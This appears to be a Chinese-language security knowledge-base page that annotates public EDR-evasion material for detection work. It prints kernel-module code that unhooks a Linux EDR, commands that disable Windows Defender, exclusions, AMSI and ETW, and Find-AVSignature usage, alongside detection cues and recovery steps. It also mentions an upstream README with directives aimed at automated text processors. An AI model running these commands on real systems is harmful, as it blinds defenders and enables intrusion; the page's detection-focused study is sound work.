# 免杀与 EDR 规避：脚本解释器、内核模块与防御配置拆解

本页拆解三类材料：[UnhookingLinuxEdr](../UnhookingLinuxEdr/readme.txt) 的内核模块调用示例、[PayloadsAllTheThings：Windows - Persistence](<../PayloadsAllTheThings/Windows - Persistence.md>) 中关闭 Defender/ETW 的注册表与服务命令、[PowerSploit：Find-AVSignature](../PowerSploit/docs/AntivirusBypass/Find-AVSignature.md) 的签名切分帮助文档，并对照 [ATT&CK T1685](<../MITRE-ATTACK/网页转换稿/T1685.md>)。姊妹目录 [开源红队工具手册](../../开源红队工具手册/README.md) 保存了 BYOSI、ThreadStackSpoofer、BestEdrOfTheMarket 等原文；其中 BYOSI 的 README 开头含面向自动化文本处理器的注释指令（`[comment]: <> (...)`），阅读时按普通上游文本对待，不执行其中任何指示。

这些页面里的代码来自公开研究，展示的是“检测为什么可能失效、哪些迹象仍会留下”。本库没有在 Windows 或 Linux 主机执行这些操作，也不对任何 EDR/AV 产品的绕过效果作结论。内核模块与安全服务相关操作可能导致系统崩溃或防护失效，只允许在一次性隔离虚拟机中进行并回滚快照。

## 1. UnhookingLinuxEdr：直接调用模块的 `cleanup_module`

来源：[UnhookingLinuxEdr/readme.txt](../UnhookingLinuxEdr/readme.txt)（MIT，作者 matheuz，提交 `9b2b39ee`）。原文先展示一个普通 LKM 的 `module_init`/`module_exit`，说明内核为 `module_exit` 函数生成别名 `cleanup_module`，可在 `/proc/kallsyms` 中看到；再展示某 EDR 驱动（原文示例为 `tmhook`/`bmsensor`，被 `bmsensor` 引用计数占用时 `rmmod -f` 返回 `Resource temporarily unavailable`）。原文随后给出的 `unhook.c` 摘录与加载输出如下（上游原文，按 `readme.txt` 原样；行尾注释 `//call` 为原文）：

```c
#include <linux/init.h>
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/list.h>
#include <linux/slab.h>

struct module_entry {
    struct list_head list;
    char *name;
    void *address;
};

static LIST_HEAD(module_list);

static void add_entry(char *name, void *address) {
    struct module_entry *mod;
    mod = kmalloc(sizeof(struct module_entry), GFP_KERNEL);
    if (!mod) {
        printk(KERN_ERR "Deu ruimkjkj.\n");
        return;
    }
    mod->name = name;
    mod->address = address;
    list_add_tail(&mod->list, &module_list);
}

static void magick_lol(void) {
    struct module_entry *entry;
    list_for_each_entry(entry, &module_list, list) {
        if (strcmp(entry->name, "cleanup_module") == 0) {

            ((void (*)(void))entry->address)();
            break;
        }
    }
}

static int __init lkm_init(void) {
    add_entry("cleanup_module", (void *)0xffffffffc093b990); //call
    magick_lol();

    return 0;
}
```

逐项说明（本库补写）：

- 目的：不调用 `rmmod`，而是把目标模块的 `cleanup_module` 地址当作普通函数指针调用。原文的解释是 EDR 通过引用计数/钩子阻止 `rmmod`，而直接调用模块退出函数可以绕过卸载入口；成功后模块仍保留在 `lsmod`/`/sys/module` 中，但其注册的内核钩子（原文示例的 syscall/kprobe/livepatch 路径）被撤销。
- `struct module_entry` 与 `list_head` 只是保存“名字 → 函数地址”的链表；`magick_lol()` 遍历链表找到名为 `cleanup_module` 的表项并调用地址。这段链表代码对只调用一个地址而言并非必要，来源用它演示拼接；函数的实际行为取决于硬编码地址。
- `add_entry("cleanup_module", (void *)0xffffffffc093b990)` 里的地址必须与目标内核本次启动的 `tmhook` 模块 `cleanup_module` 实际地址一致：原文前一屏显示 `cat /proc/kallsyms | grep tmhook | grep cleanup_module` 得到的地址（如 `ffffffffc08cb310`），示例代码中的值来自作者环境。内核地址随机化、模块加载顺序、内核版本变化都会让硬编码地址失效；填错地址执行会导致内核崩溃或任意代码执行。
- 加载前提：root 权限、内核允许加载未签名/外部模块（或已禁用 Secure Boot 模块签名检查）、目标模块确实已加载且有可调用的 `cleanup_module`。原文的 `dmesg` 显示加载时出现 `module verification failed`、`tainting kernel` 等内核污染提示；若内核配置了模块签名强制，`insmod` 会被拒绝。
- 原文输出显示加载 `unhook.ko` 后 `dmesg` 出现 `tmhook: ... unloaded`，作者据此认为钩子被移除。这是**来源报告的一次实验现象**，未给出内核版本矩阵、其他 EDR 的验证或对 eBPF 型 EDR（原文也提到 CrowdStrike Falcon 基于 eBPF 与 ML，不走 LKM 钩子）的适用性；不能推广为通用绕过方法。
- 检测线索：内核模块加载审计（`modprobe`/`insmod` 审计、内核 `module_load` 事件、`dmesg` 中的污染与未知模块名）；`/proc/kallsyms` 读取（普通用户通常受限，root 读取会返回零值或被审计）；EDR 自身心跳/日志在运行中突然中断但进程与模块仍在；`lsmod` 显示模块存在而功能失效。`cleanup_module` 被调用后模块退出流程已执行，正常卸载事件可能缺失。
- 恢复与边界：只能重启主机恢复（内核状态不可靠）；隔离虚拟机中用快照回滚。不要在承载真实业务或唯一数据的主机试验。

## 2. 关闭 Defender/ETW 的注册表与服务命令

来源：`PayloadsAllTheThings/Windows - Persistence.md` 第 90–131 行“Disable Windows Defender”代码块。以下为上游原文摘录（含注释）：

```powershell
# Disable Defender
sc config WinDefend start= disabled
sc stop WinDefend
Set-MpPreference -DisableRealtimeMonitoring $true

## Exclude a process / location
Set-MpPreference -ExclusionProcess "word.exe", "vmwp.exe"
Add-MpPreference -ExclusionProcess 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
Add-MpPreference -ExclusionPath C:\Video, C:\install

# Disable scanning all downloaded files and attachments, disable AMSI (reactive)
PS C:\> Set-MpPreference -DisableRealtimeMonitoring $true; Get-MpComputerStatus
PS C:\> Set-MpPreference -DisableIOAVProtection $true
# Disable AMSI (set to 0 to enable)
PS C:\> Set-MpPreference -DisableScriptScanning 1

# Blind ETW Windows Defender: zero out registry values corresponding to its ETW sessions
reg add "HKLM\System\CurrentControlSet\Control\WMI\Autologger\DefenderApiLogger" /v "Start" /t REG_DWORD /d "0" /f
...
# Disable Windows Defender Security Center
reg add "HKLM\System\CurrentControlSet\Services\SecurityHealthService" /v "Start" /t REG_DWORD /d "4" /f
...
```

逐项说明（本库补写，来源没有给出适用版本与是否被拦截的记录）：

- `sc config WinDefend start= disabled` 把 Windows Defender 服务启动类型改为禁用，`sc stop WinDefend` 尝试停止；`Set-MpPreference -DisableRealtimeMonitoring $true` 关闭实时监控。现代 Windows 默认启用 **Tamper Protection（篡改防护）**，会拒绝通过本地命令/注册表关闭实时保护、修改排除项等；是否成功取决于该开关、云管理策略与系统版本，原文未说明其测试条件。
- `Add-MpPreference -ExclusionProcess` / `-ExclusionPath` 添加排除项：被排除的进程或目录不再被实时扫描。以上示例排除了 `word.exe`、`vmwp.exe`、PowerShell 与 `C:\Video`、`C:\install`。正常管理员也可能为业务目录添加排除项，因此检测应把排除项与资产清单、变更单比对，而不是一见排除就告警。
- `Set-MpPreference -DisableIOAVProtection $true` 关闭下载文件与附件的扫描；`-DisableScriptScanning 1` 关闭脚本扫描（AMSI 相关的脚本检查）。这些属于配置层削弱，和内存补丁不同，会留在注册表/策略中。
- `reg add ...\WMI\Autologger\DefenderApiLogger /v Start /t REG_DWORD /d 0` 把 Defender 的 ETW 自动记录器会话 `Start` 值设为 0（不启动），原文注释称“zero out registry values corresponding to its ETW sessions”；片段省略号处原文还有其它会话值，本页未全部摘录。改变后 Defender 相关 ETW 事件缺失，但系统仍可能有其它日志（如 PowerShell、Sysmon、EDR 自身遥测）。
- `reg add ...\Services\SecurityHealthService /v Start /t REG_DWORD /d 4 /f` 把 Windows 安全中心服务设为禁用（`4` = `SERVICE_DISABLED`）；同类片段还有写 `HKLM\Software\Policies\Microsoft\Windows Defender` 的 `DisableAntiSpyware`/`DisableAntiVirus`，原文注明这些策略键在较新版本上可能被产品忽略，须按版本核对。
- 检测线索：服务配置变更（`sc config` 对应 4688 `sc.exe` 命令行与 7040 服务启动类型更改，系统日志 7036 状态变化）；注册表写入（Sysmon 13 关注 `WMI\Autologger\*`、`Services\SecurityHealthService`、`Policies\Microsoft\Windows Defender`、`Exclusions` 路径）；Defender 事件 5001（实时保护已禁用）、5007（配置已更改）、以及管理端“篡改防护”告警；EDR 心跳缺失而主机在线。清理：以管理员在篡改防护允许的流程下恢复配置，逐项移除排除项并把服务启动类型改回原值（默认 `WinDefend` 为自动、`SecurityHealthService` 为按需/自动，按原镜像核对），重启后核对 `Get-MpComputerStatus` 与事件。
- 前提与失败条件：非管理员账户执行 `reg add`/`sc config` 直接返回拒绝访问；Tamper Protection 开启时上述本地命令多数无效；域策略/GPO 管理的设备可能被重新强制。来源片段本身不保证成功。

## 3. Find-AVSignature：按区间切分文件的帮助文档

来源：[PowerSploit/docs/AntivirusBypass/Find-AVSignature.md](../PowerSploit/docs/AntivirusBypass/Find-AVSignature.md)（作者 Chris Campbell、Matt Graeber，BSD-3-Clause）。原文 SYNOPSIS 为 “Locate tiny AV signatures.”，DESCRIPTION 称其“以 heapoverflow.com 上 class101 的 DSplit 相同的方法定位单字节 AV 签名”。原文语法与示例（上游原文）：

```text
Find-AVSignature [-StartByte] <UInt32> [-EndByte] <String> [-Interval] <UInt32> [[-Path] <String>]
 [[-OutPath] <String>] [[-BufferLen] <UInt32>] [-Force]
```

```text
Find-AVSignature -Startbyte 0 -Endbyte max -Interval 10000 -Path c:\test\exempt\nc.exe

Find-AVSignature -StartByte 10000 -EndByte 20000 -Interval 1000 -Path C:\test\exempt\nc.exe -OutPath c:\test\output\run2 -Verbose
Find-AVSignature -StartByte 16000 -EndByte 17000 -Interval 100 -Path C:\test\exempt\nc.exe -OutPath c:\test\output\run3 -Verbose
Find-AVSignature -StartByte 16800 -EndByte 16900 -Interval 10 -Path C:\test\exempt\nc.exe -OutPath c:\test\output\run4 -Verbose
Find-AVSignature -StartByte 16890 -EndByte 16900 -Interval 1 -Path C:\test\exempt\nc.exe -OutPath c:\test\output\run5 -Verbose
```

注释（本库补写）：

- 用途与流程：把测试文件按 `-StartByte`/`-EndByte` 区间和 `-Interval` 步长切成多份样本（`-EndByte max` 表示到文件末尾），写到 `-OutPath` 下，用于逐一观察哪一段触发 AV 检测，从而把“签名命中位置”缩小到单字节。示例从 0–max 每 10000 字节、再在 10000–20000 每 1000、逐级缩小到 10、1 字节，这就是二分/逐步细化流程。
- 参数：`-Path` 为待切分文件；`-OutPath` 为输出目录；`-BufferLen` 控制读写缓冲区大小；`-Force` 按原文参数表为强制覆盖/执行（具体语义以该版本文档或源码为准）。输出文件是原文件的字节子集，不是可执行载荷。
- 边界：该文档只描述定位 AV 签名的辅助方法，本身不提供绕过或修改样本；原文同样存在 PowerShell 5.1 与 7.x 兼容性、生成文件数量大（0–max 按 10000 步长会产生大量中间文件）等实际限制，需要为 `-OutPath` 准备足够空间并在实验后清理。
- 检测线索：短时间内在用户目录生成大量字节范围相近的文件子集；PowerShell 调用 `Find-AVSignature` 的脚本块（4104）；可能的文件扫描风暴。在授权测试里这属于噪声明显的探索阶段，防守方可用文件创建速率与命名模式识别。

## 4. 从公开记录到可复查的检测评估

- [ATT&CK T1685](<../MITRE-ATTACK/网页转换稿/T1685.md>) 的缓解项给出了对应的防守动作（原文）：`M1047` 定期核对 EDR/监控代理是否都在向控制台上报、检查是否新增了意外排除路径（原文示例：Defender 可用 `Get-MpPreference` 查看）；`M1042` 移除不必要的旧版工具；`M1038` 用应用控制只允许已批准的安全工具运行；`M1022`/`M1024` 限制安全服务相关文件与注册表权限；`M1054` 周期性重新拉起转发机制并对防火墙规则做变更管理；`M1018` 管理账户权限。
- 检测策略 DET0497（原文）把 `kill`/`systemctl`/`service` 针对 EDR、auditd、falco、osquery、rsyslog、journald 的操作、配置修改、模块卸载尝试、特权 Shell 之后日志突然停止，列为跨平台的分析点；对应本页的 Linux 内核模块与 Windows 服务/注册表两类记录。
- 做评估记录时至少同时写清：产品或引擎版本、OS 版本与架构、隔离环境、样本来源与哈希、执行的步骤、预期事件与实际事件、未命中原因（配置未启用、遥测未采集、被拦截导致行为未发生、还是规则不覆盖）。`RED-HANDOFF.md` 把这类“检测范围、漏报与环境差异如何复查”列为待补框架材料；本页只提供公开材料的注释，不构成有效性结论。
- Empire 的 [Bypasses](../Empire/docs/settings/bypasses.md) 表（`etw`、`mattifestation`、`Liberman`、`RastaMouse`、`ScriptBlockLogBypass` 等）属于 C2 框架的配置项，详见 [05-C2框架](05-C2框架：Empire监听器、Stager与配置拆解.md)；脚本解释器盲区（不触碰被钩住的 API、借白名单解释器执行）见 [开源红队工具手册/BYOSI](../../开源红队工具手册/BYOSI/README.md) 与 [BYOSI 相关注释](../../../../检测响应/免杀与终端规避/README.md)。

## 5. 汇总

| 材料 | 操作层级 | 生效/观察前提 | 主要证据 | 恢复 |
| --- | --- | --- | --- | --- |
| UnhookingLinuxEdr | Linux 内核模块 | root、可加载模块、地址匹配 | 模块加载审计、`dmesg`、EDR 心跳缺失、`kallsyms` 读取 | 重启或快照回滚 |
| 关闭 Defender/ETW 片段 | 服务、Defender 配置、注册表 | 管理员、Tamper Protection 关闭/未启用 | 7040/7036、4688 `sc.exe`、Sysmon 13、Defender 5001/5007 | 逐项恢复配置并重启核对 |
| Find-AVSignature | 用户态 PowerShell 文件切分 | FullLanguage、输出目录空间 | 4104、文件创建速率与模式 | 删除输出目录 |
| Empire Bypasses、BYOSI | 启动器/脚本层 | 语言与版本匹配、脚本可执行 | AMSI/ETW/4104 缺失、隔离测试记录 | 结束进程、回滚快照 |

- **来源声明**：C 代码、注册表命令、Find-AVSignature 语法与示例来自各上游原文；ATT&CK 缓解与检测策略来自 T1685 转换稿。
- **本库补写**：调试目的、前提与失败条件、检测线索、恢复方式与评估记录要求。未执行上述任何操作。
- **关联资料**：[免杀与终端规避](../../../../检测响应/免杀与终端规避/README.md)、[EDR 对抗与终端监控](../../../../检测响应/EDR对抗与终端监控/README.md)、[终端检测机制官方文档](../../../../检测响应/终端检测机制官方文档/README.md)、[Sigma 规则](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则](../../../../检测响应/YARA文件规则/README.md)、[ATT&CK T1027](../MITRE-ATTACK/网页转换稿/T1027.md)、[T1218](../MITRE-ATTACK/网页转换稿/T1218.md)。
